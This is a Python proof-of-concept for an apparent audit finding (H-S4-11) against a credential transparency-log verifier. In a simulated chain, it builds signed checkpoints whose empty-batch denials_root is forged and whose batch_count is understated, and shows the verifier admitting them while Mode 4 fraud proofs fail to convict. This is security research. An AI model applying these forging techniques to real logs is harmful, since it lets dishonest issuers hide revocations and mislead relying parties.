#!/usr/bin/env python3
"""PoC for H-S4-11 (Class I — HIGH): Unprovable Empty-Batch `denials_root` Tampering
& `batch_count` Undercounting in `0x14` Transparency Logs & Mode 4 Fraud Proofs.

Normative Citations & Code Locations:
  - spec/SPEC-05-contracts-and-credentials.md §6 item 4 (Mode 4, L220 & L226-227)
  - tools/seallink_verifier.py:
      - verify_log_checkpoint (L11785-12331): never checks `batch_count == 0 => denials_root == SMT_EMPTY_ROOT`
        (root seq==1) or `batch_count == 0 => denials_root == prev_head.denials_root` (stateful seq>=2)!
      - verify_log_fraud Mode 4 genesis (L13423-13435), structured continuation (L13463-13480), AND
        raw `cp_next_raw_hex` continuation (L13386-13413): ALL omit empty-batch `denials_root` invariance!
      - tools/seallink_ref.py:verify_merkle_proof (L3105-3133): caps `len(steps) <= 16`, never checks
        `len(steps) <= ceil(log2(cp.batch_count))`!

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. POSITIVE EXPLOIT #1A (Root Genesis Empty-Batch `denials_root` Corruption — 100% Unprovable!):
     - Dishonest operator anchors root genesis `cp_1` (`seq=1, batch_count=0, batch_root=EMPTY_BATCH_ROOT`)
       with random preimage-less `denials_root = "de"*32 != SMT_EMPTY_ROOT`.
     - `verify_log_checkpoint(cp_1)` returns **ADMIT**!
     - `verify_log_fraud` Mode 4 genesis (`cp_prev` omitted) returns **REFUSE CHAIN_FRAME_INVALID** (zero closure!).
  2. POSITIVE EXPLOIT #1B (Continuation Empty-Batch `denials_root` Corruption — 100% Unprovable!):
     - Dishonest operator anchors honest `cp_1_ok` (`denials_root = SMT_EMPTY_ROOT`), then `cp_2_evil`
       (`seq=2, batch_count=0, batch_root=EMPTY_BATCH_ROOT, denials_root="ab"*32 != cp_1_ok.denials_root`).
     - Stateful `verify_log_checkpoint(cp_2_evil, journal=j)` returns **ADMIT**!
     - BOTH structured Mode 4 AND raw `cp_next_raw_hex` Mode 4 return **REFUSE CHAIN_FRAME_INVALID**!
  3. POSITIVE EXPLOIT #2 (`batch_count` Undercounting):
     - Dishonest operator batches 4 credentials into depth-2 `batch_root` while declaring `batch_count = 1`
       and `cumulative_entries_count = 1`.
     - `verify_credential` returns **ADMIT** on ALL 4 credentials!
  4. NEGATIVE CONTROL:
     - When `cp_2_evil` violates a checked Mode 4 invariant (`cumulative_entries_count` mismatch),
       `verify_log_fraud` Mode 4 immediately convicts `LOG_COMPROMISED`!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-11:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-11-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)], "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    ch = _make_chain()

    iss_own = _kp("iss-owner")
    iss_cred = _kp("iss-cred")
    seal_k = _kp("seal")
    subj_own = _kp("subj-owner")
    iss_reg = {"txid": _h32("iss-reg"), "vout": 0}
    subj_reg = {"txid": _h32("subj-reg"), "vout": 0}
    for nm, reg, op, vo in (("id/uni", iss_reg, iss_own["owner_pol"], {"link": {"cred": iss_cred["xonly"]}}), ("id/alice", subj_reg, subj_own["owner_pol"], {})):
        rec = make_name_history(nm, reg, op, vo, first_height=748000, update_height=748500)
        for u in rec["updates"]:
            uh = u["confirmed_height"]
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
        ch["names"][nm] = rec

    iss_pin = {"name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [iss_cred["xonly"]]}}
    subj_pin = {"name": "id/alice", "owner_policy": subj_own["owner_pol"], "registration": subj_reg}

    def _anchor(cp_p: dict[str, Any], tid: str, h: int, prev_op: dict[str, Any]) -> tuple[dict[str, Any], str]:
        env = sl.sign_envelope(cp_p, [iss_cred["sk"]])
        assert validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", env) is None
        _add_tx(
            ch, tid, h,
            {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(env)).hex(), "value_sat": 0},
             "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}},
            inputs=[_w_in(ch, prev_op["txid"], prev_op["vout"], seal_k)],
        )
        ch["txs"][prev_op["txid"]]["outputs"][str(prev_op["vout"])]["spent_by_txid"] = tid
        return env, sl.checkpoint_state_id(cp_p)

    # === EXPLOIT 1A: Root Genesis seq==1 with batch_count=0 and garbage denials_root ===
    g1_tx = _h32("g1-gen")
    _add_tx(ch, g1_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}})
    g1_op = {"txid": g1_tx, "vout": 0}
    l_gen = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, g1_op)
    tx_g1 = _h32("g1-cp1")
    cp_g1, _ = _anchor({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": "de" * 32, "genesis": GENESIS,
        "genesis_seal_outpoint": g1_op, "issuer": iss_pin, "log_id": l_gen, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": g1_op,
        "role": "cred", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, tx_g1, 749001, g1_op)

    assert v.verify_log_checkpoint(cp_g1, tx_g1, _clean_ch(ch)).verdict == "ADMIT", "Corrupted empty-batch genesis ADMITTED!"
    f_gen = {
        "cp_next": cp_g1, "cp_next_txid": tx_g1, "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS, "genesis_seal_outpoint": g1_op, "log_id": l_gen, "network": "main",
        "role": "cred", "type": "seallink-log-fraud/1",
    }
    assert validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_gen) is None
    r_fg = v.verify_log_fraud(f_gen, _clean_ch(ch))
    assert r_fg.verdict == "REFUSE" and r_fg.refusal_code == "CHAIN_FRAME_INVALID", r_fg

    # === EXPLOIT 1B: Continuation seq==2 with batch_count=0 and mutated denials_root ===
    g2_tx = _h32("g2-gen")
    _add_tx(ch, g2_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}})
    g2_op = {"txid": g2_tx, "vout": 0}
    l_cont = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, g2_op)
    tx_c1 = _h32("c-cp1")
    cp_c1, sid_c1 = _anchor({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": g2_op, "issuer": iss_pin, "log_id": l_cont, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": g2_op,
        "role": "cred", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, tx_c1, 749001, g2_op)

    j_cont = FencedJournal(_h32("j-s4-11"), chain_scope=("main", GENESIS))
    assert v.verify_log_checkpoint(cp_c1, tx_c1, _clean_ch(ch), journal=j_cont).verdict == "ADMIT"

    tx_c2 = _h32("c-cp2")
    cp_c2, _ = _anchor({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([sl.ckpt_leaf(1, sid_c1)]).hex(),
        "cumulative_entries_count": 0, "denials_root": "ab" * 32, "genesis": GENESIS,
        "genesis_seal_outpoint": g2_op, "issuer": iss_pin, "log_id": l_cont, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": sid_c1,
        "prev_log_outpoint": {"txid": tx_c1, "vout": 1}, "role": "cred", "seq": 2, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, tx_c2, 749002, {"txid": tx_c1, "vout": 1})

    # Stateful checkpoint verification ADMITS cp_c2 despite batch_count==0 mutating denials_root!
    assert v.verify_log_checkpoint(cp_c2, tx_c2, _clean_ch(ch), journal=j_cont).verdict == "ADMIT"

    # Mode 4 structured REFUSES (unprovable!)
    f_c2_struct = {
        "cp_next": cp_c2, "cp_next_txid": tx_c2, "cp_prev": cp_c1, "cp_prev_txid": tx_c1,
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS, "genesis_seal_outpoint": g2_op,
        "log_id": l_cont, "network": "main", "peaks": [], "role": "cred", "type": "seallink-log-fraud/1",
    }
    assert validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_c2_struct) is None
    r_fs = v.verify_log_fraud(f_c2_struct, _clean_ch(ch))
    assert r_fs.verdict == "REFUSE" and r_fs.refusal_code == "CHAIN_FRAME_INVALID", r_fs

    # Mode 4 raw `cp_next_raw_hex` ALSO REFUSES (unprovable!)
    f_c2_raw = {
        "cp_next_raw_hex": sl.jcs_encode(cp_c2).hex(), "cp_next_txid": tx_c2, "cp_prev": cp_c1, "cp_prev_txid": tx_c1,
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS, "genesis_seal_outpoint": g2_op,
        "log_id": l_cont, "network": "main", "peaks": [], "role": "cred", "type": "seallink-log-fraud/1",
    }
    assert validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_c2_raw) is None
    r_fr = v.verify_log_fraud(f_c2_raw, _clean_ch(ch))
    assert r_fr.verdict == "REFUSE" and r_fr.refusal_code == "CHAIN_FRAME_INVALID", r_fr

    # === EXPLOIT 2: batch_count=1 Undercounting on a 4-Item Depth-2 Batch Tree ===
    g3_tx = _h32("g3-gen")
    _add_tx(ch, g3_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}})
    g3_op = {"txid": g3_tx, "vout": 0}
    l_uc = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, g3_op)
    creds = []
    leaves_uc = []
    for idx in range(4):
        cp_cred = {
            "claims": {"slot": idx}, "credential_kind": "diploma", "genesis": GENESIS,
            "issued_at": ch["block_times"]["749001"], "issuer": iss_pin, "lifecycle": "log_tracked",
            "log_id": l_uc, "network": "main", "not_before_height": 749000,
            "subject": {"mode": "name", "name_pin": subj_pin}, "type": "seallink-credential/1",
        }
        ce = sl.sign_envelope(cp_cred, [iss_cred["sk"]])
        creds.append(ce)
        leaves_uc.append(sl.log_entry_digest(0x01, sl.content_addr(ce)))
    broot_uc, bproofs_uc = sl.build_log_batch_root(leaves_uc)
    assert all(len(bproofs_uc[lf]["steps"]) == 2 for lf in leaves_uc), "Depth-2 tree with 4 leaves"
    tx_uc1 = _h32("uc-cp1")
    cp_uc1, _ = _anchor({
        "batch_count": 1,  # LIES: claims 1 item, actually commits 4 items!
        "batch_root": broot_uc, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": g3_op, "issuer": iss_pin, "log_id": l_uc, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": g3_op,
        "role": "cred", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, tx_uc1, 749001, g3_op)

    for ce, lf in zip(creds, leaves_uc):
        dk_i = f"cred:{sl.object_id(ce['payload'])}|*"
        res_i = v.verify_credential(ce, None, _clean_ch(ch), log_ctx={
            "batch_proof": bproofs_uc[lf], "checkpoint": cp_uc1, "checkpoint_txid": tx_uc1,
            "smt_proof": sl.smt_prove({}, dk_i),
        })
        assert res_i.verdict == "ADMIT", f"Expected undercounted cred ADMIT, got {res_i}"

    # === NEGATIVE CONTROL: Mode 4 DOES convict a checked violation (cumulative_entries_count mismatch) ===
    g4_tx = _h32("g4-gen")
    _add_tx(ch, g4_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}})
    g4_op = {"txid": g4_tx, "vout": 0}
    l_neg = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, g4_op)
    tx_n1 = _h32("n-cp1")
    cp_n1, _ = _anchor({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 5,  # mismatch vs batch_count=0!
        "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": g4_op, "issuer": iss_pin, "log_id": l_neg, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": g4_op,
        "role": "cred", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, tx_n1, 749001, g4_op)
    f_neg = {
        "cp_next": cp_n1, "cp_next_txid": tx_n1, "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS, "genesis_seal_outpoint": g4_op, "log_id": l_neg, "network": "main",
        "role": "cred", "type": "seallink-log-fraud/1",
    }
    r_neg = v.verify_log_fraud(f_neg, _clean_ch(ch))
    assert r_neg.verdict == "ADMIT" and r_neg.details["closure_cause"] == "LOG_COMPROMISED", r_neg

    print("PASS H-S4-11 (Class I HIGH): Empty-batch (batch_count==0) garbage denials_root on BOTH root genesis "
          "and continuation ADMITTED in verify_log_checkpoint and remained 100% unprovable across Mode 4 genesis, "
          "structured, and raw; 4 credentials in depth-2 batch_root with batch_count=1 ALL ADMITTED; control convicted.")


if __name__ == "__main__":
    main()
